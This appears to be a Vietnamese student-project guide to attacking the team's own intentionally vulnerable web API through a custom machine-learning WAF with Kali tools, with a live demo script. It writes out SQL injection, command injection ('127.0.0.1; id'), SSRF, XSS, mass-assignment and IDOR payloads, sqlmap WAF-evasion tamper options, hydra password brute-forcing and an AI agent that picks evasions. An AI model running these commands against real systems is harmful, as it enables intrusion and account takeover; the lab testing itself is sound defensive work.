# Hướng Dẫn Dùng Công Cụ Kali Linux Tấn Công & Kiểm Thử Web API (PBL6)

Tài liệu này tổng hợp các công cụ có sẵn (hoặc cài chuẩn) trên **Kali Linux** dùng để trinh sát, dò tìm và tấn công **Web API** thông qua **WAF Gateway (`:8000` hoặc link Cloudflare Tunnel)**.

> **Quy ước biến mục tiêu trong toàn bộ ví dụ:**
> ```bash
> export TARGET="http://192.168.1.15:8000"        # Thay bằng IP LAN máy Blue Team
> # Hoặc qua Cloudflare Tunnel:
> # export TARGET="https://waf.vcong.ggff.net"
> ```
> - Khi WAF ở chế độ **`ACTIVE_BLOCKING`**: phần lớn payload sẽ bị chặn **`403 Forbidden`** hoặc **`429 Too Many Requests`** và nhảy cảnh báo lên **SOC Dashboard** theo thời gian thực.
> - Khi muốn **chứng minh API đích thực sự có lỗ hổng** nếu không có WAF bảo vệ: chuyển WAF sang **`MONITOR_ONLY`** trên SOC Dashboard trong lúc test, sau đó bật lại **`ACTIVE_BLOCKING`**.

---

## 1. `curl` — Gửi Request Thủ Công & Kiểm Chứng Nhanh

**Công dụng:** Kiểm tra kết nối, đọc OpenAPI spec, test nhanh SQLi, SSRF, RCE, BOLA/IDOR, Mass Assignment.

### Ví dụ mẫu
```bash
# 1) Trinh sát OpenAPI Schema
curl -s "$TARGET/api/proxy/api/v1/vulnerable/openapi.json" | head -n 30

# 2) Test SQL Injection (kỳ vọng WAF trả 403)
curl -i "$TARGET/api/proxy/api/v1/books/?q=%27%20OR%201%3D1--"

# 3) Test SSRF nhắm vào metadata / loopback nội bộ (kỳ vọng WAF trả 403)
curl -i -X POST "$TARGET/api/proxy/api/v1/vulnerable/books/fetch-cover/" \
  -H "Content-Type: application/json" \
  -d '{"url":"http://127.0.0.1:8000/health"}'

# 4) Test Command Injection / RCE (kỳ vọng WAF trả 403)
curl -i -X POST "$TARGET/api/proxy/api/v1/vulnerable/admin/ping/" \
  -H "Content-Type: application/json" \
  -d '{"host":"127.0.0.1; id"}'

# 5) Test BOLA / IDOR (duyệt liên tiếp nhiều ID đơn hàng)
for id in $(seq 1 12); do
  code=$(curl -s -o /dev/null -w "%{http_code}" "$TARGET/api/proxy/api/v1/vulnerable/orders/$id/")
  echo "Order $id -> HTTP $code"
done
```

---

## 2. `ffuf` — Fuzzing Endpoint & Tham Số Web API

**Công dụng:** Dò tìm endpoint ẩn, path API, hoặc fuzz giá trị tham số ở tốc độ cao (trên WAF có Rate Limiter nên sẽ kích hoạt `429` nếu bắn quá nhanh).

### Ví dụ mẫu
```bash
# Dò endpoint API dưới /api/proxy/api/v1/ (giảm tốc độ -rate 20 để quan sát trước khi dính 429)
ffuf -u "$TARGET/api/proxy/api/v1/FUZZ" \
  -w /usr/share/seclists/Discovery/Web-Content/api/api-endpoints.txt \
  -mc 200,401,403,405 \
  -rate 20

# Fuzz ID để kiểm tra BOLA/IDOR
ffuf -u "$TARGET/api/proxy/api/v1/vulnerable/orders/FUZZ/" \
  -w <(seq 1 30) \
  -mc all
```

---

## 3. `sqlmap` — Tự Động Khai Thác SQL Injection

**Công dụng:** Tự động phát hiện và khai thác SQLi; hỗ trợ `--tamper` để thử né tránh WAF (rất hợp để demo Blue Team Hybrid chống evasion).

### Ví dụ mẫu
```bash
# 1) Bắn SQLi cơ bản (WAF sẽ chặn 403 ngay ở những probe đầu)
sqlmap -u "$TARGET/api/proxy/api/v1/books/?q=python" \
  -p q \
  --batch \
  --level=2 --risk=1

# 2) Thử kỹ thuật né tránh WAF bằng tamper script (chèn comment /**/, đổi toán tử)
sqlmap -u "$TARGET/api/proxy/api/v1/books/?q=python" \
  -p q \
  --tamper=space2comment,between,randomcase \
  --delay=0.5 \
  --batch \
  --dbs
```

---

## 4. `commix` — Tự Động Khai Thác Command Injection (RCE)

**Công dụng:** Kiểm thử lỗ hổng thực thi lệnh hệ điều hành trên tham số JSON/query (ví dụ endpoint `/admin/ping/`).

### Ví dụ mẫu
```bash
commix --url="$TARGET/api/proxy/api/v1/vulnerable/admin/ping/" \
  --data='{"host":"127.0.0.1"}' \
  --batch \
  --os-cmd="whoami"
```

---

## 5. `nikto` — Quét Lỗ Hổng & Cấu Hình Web Server

**Công dụng:** Quét nhanh các đường dẫn nhạy cảm, header thiếu bảo mật, file cấu hình lộ lọt.

### Ví dụ mẫu
```bash
nikto -h "$TARGET/api/proxy/" -Tuning 123b -maxtime 60s
```

---

## 6. `xsstrike` (hoặc `dalfox`) — Kiểm Thử Cross-Site Scripting (XSS)

**Công dụng:** Phát hiện và sinh payload XSS biến thể để thử qua bộ lọc WAF.

### Ví dụ mẫu
```bash
# Dùng XSStrike (nếu đã cài trên Kali)
xsstrike -u "$TARGET/api/proxy/api/v1/books/?q=test" --crawl=0

# Hoặc test nhanh XSS bằng curl
curl -i "$TARGET/api/proxy/api/v1/books/?q=%3Cscript%3Ealert(1)%3C/script%3E"
curl -i "$TARGET/api/proxy/api/v1/books/?q=%3Cimg%20src%3Dx%20onerror%3Dalert(1)%3E"
```

---

## 7. `hydra` — Brute-force Đăng Nhập API

**Công dụng:** Thử dò mật khẩu tài khoản đăng nhập để kiểm chứng cơ chế Rate Limit (`429`) và Account Lockout.

### Ví dụ mẫu
```bash
hydra -l demo -P /usr/share/wordlists/rockyou.txt \
  -t 4 -V \
  192.168.1.15 -s 8000 \
  http-post-form "/api/proxy/login/:username=^USER^&password=^PASS^:Invalid|403|429"
```

---

## 8. Burp Suite (Repeater & Intruder) — Tấn Công Logic API Thủ Công

**Công dụng:** Công cụ mạnh nhất để test **Mass Assignment**, **BOLA/IDOR**, **Privilege Escalation** và chỉnh sửa JSON payload trực quan.

### Quy trình demo mẫu với Burp Suite
1. Mở **Burp Suite** → tab **Proxy → Intercept off** → mở trình duyệt tích hợp trỏ vào `$TARGET/api/proxy/`.
2. Gửi request `POST /api/proxy/api/v1/vulnerable/users/profile/update/` sang **Repeater**, thử thêm trường nhạy cảm để test **Mass Assignment**:
   ```json
   {
     "first_name": "Attacker",
     "is_staff": true,
     "role": "admin"
   }
   ```
3. Quan sát WAF trả **`403 Forbidden`** (hoặc đối chiếu log **Mass Assignment** trên SOC Dashboard).

---

## 9. Kịch Bản Demo Chi Tiết Trước Hội Đồng (Kali + Wireshark + Blue Team SOC)

### Chuẩn bị trước giờ demo (2 phút)
1. **Máy Blue Team (Windows):**
   - Mở **Blue Team SOC Dashboard** (`http://127.0.0.1:3000` hoặc `:3001`), kiểm tra chấm xanh `Upstream` và nút chế độ đang ở **`ACTIVE_BLOCKING`**.
   - Bấm **Clear Logs** để bảng sự kiện sạch về `0`.
   - Mở **Wireshark** → chọn card mạng LAN (hoặc `Adapter for loopback traffic capture` nếu test 1 máy) → nhập filter:
     ```text
     http && tcp.port == 8000
     ```
2. **Máy Red Team (Kali Linux):**
   - Đặt biến mục tiêu: `export TARGET="http://<IP-LAN-BLUE>:8000"`.
   - Kiểm tra kết nối: `curl -s "$TARGET/health"`.

---

### Các bước trình diễn trực tiếp (5–7 phút)

#### Bước 1: Trinh sát API qua WAF Gateway (1 phút)
- Trên **Kali**:
  ```bash
  curl -s "$TARGET/api/proxy/api/v1/vulnerable/openapi.json" | head -n 20
  ```
- **Giải thích:** Traffic hợp lệ đi qua WAF bình thường (`200 OK`).

#### Bước 2: Bắn tấn công bằng tool Kali khi bật `ACTIVE_BLOCKING` (2 phút)
- Trên **Kali**, chạy lần lượt `curl` SQLi và `sqlmap`:
  ```bash
  curl -i "$TARGET/api/proxy/api/v1/books/?q=%27%20OR%201%3D1--"
  sqlmap -u "$TARGET/api/proxy/api/v1/books/?q=python" -p q --batch --level=2 --risk=1
  ```
- **Trên SOC Dashboard:** Chỉ vào bảng **Live Security Events** thấy các dòng `BLOCKED 403` (`SQLi`) và `429` nhảy lên ngay lập tức; bấm **Inspect** một dòng để show **3 tầng chấm điểm (Rule + XGBoost 27-D + Isolation Forest)** và tab **27-D Vector**.

#### Bước 3: Mở Wireshark chứng minh gói tin thực tế & chống lộ oracle (1 phút)
- Trên **Wireshark**: chọn 1 gói `POST/GET` tấn công ở Bước 2 → chuột phải → **Follow → HTTP Stream**.
- **Chỉ cho hội đồng 2 điểm:**
  1. Request từ IP máy Kali mang nguyên payload độc hại gửi vào cổng `:8000`.
  2. Response từ WAF trả **`HTTP/1.1 403 Forbidden`** và **không hề lộ** header `X-WAF-Risk-Score` hay chi tiết rule (`EXPOSE_DEBUG_HEADERS=false`).

#### Bước 4: Đối chứng `MONITOR_ONLY` — Chứng minh API đích có lỗ hổng thật (1 phút)
- Trên **SOC Dashboard**: bấm nút chuyển WAF sang **`MONITOR_ONLY`**.
- Trên **Kali**: bắn lại 1 lệnh `curl` hoặc `commix` / `curl` SSRF:
  ```bash
  curl -i -X POST "$TARGET/api/proxy/api/v1/vulnerable/admin/ping/" \
    -H "Content-Type: application/json" -d '{"host":"127.0.0.1"}'
  ```
- **Giải thích:** Khi không chặn, request đi thẳng tới API đích (và SOC vẫn ghi nhận cảnh báo giám sát); ngay sau đó bấm trả WAF về **`ACTIVE_BLOCKING`**.

#### Bước 5: Kết hợp Red Team AI (`attack-lab` Dueling Double-DQN) (1–2 phút)
- Chạy `attack-lab` để so sánh với tool truyền thống ở Bước 2: AI tự động chọn kỹ thuật biến đổi (tamper/evasion) dựa trên phản hồi WAF thay vì bắn payload cố định theo wordlist.
